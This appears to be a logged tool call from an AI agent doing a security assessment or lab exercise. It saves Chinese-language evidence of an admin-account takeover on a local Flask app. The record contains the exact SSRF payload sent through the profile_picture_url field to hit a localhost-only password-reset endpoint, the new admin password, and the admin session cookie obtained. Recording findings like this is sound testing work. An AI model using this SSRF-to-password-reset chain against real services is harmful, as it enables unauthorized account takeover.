# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:32933/ (Flask/Werkzeug, 运行于 docker 容器 172.18.0.2:80)。漏洞链已打通：(1) 注册普通用户 pwner01 并登录，session cookie 为 username 明文字段签名；(2) POST /profile 的 profile_picture_url 参数存在 SSRF，服务端会自行发起请求并把响应写到 /static/uploads/；(3) 因宿主机访问 /reset_password 时容器内 remote_addr 是 docker 网关故返回 403 Unauthorized，而 SSRF 走容器内 127.0.0.1:80 满足 localhost 限制。实际利用报文：POST /profile 表单 profile_picture_url=http://127.0.0.1/reset_password?username=admin\u0026newpassword=NewAdmin123! ，响应 200 且回显 \u003cimg src=\"/static/uploads/reset_passwordusernameadminnewpasswordNewAdmin123\"\u003e，证明请求被执行；(4) POST /login username=admin password=NewAdmin123! 返回 302 Location: /profile，Set-Cookie: session=eyJ1c2VybmFtZSI6ImFkbWluIn0.aw49nA.X4SgSeXshK5PSKnOfs1TDzKxxqc，admin 账号被成功接管。","evidence_id":"ssrf-reset-admin-32933","identifier":"save_ssrf_admin_takeover"}
```

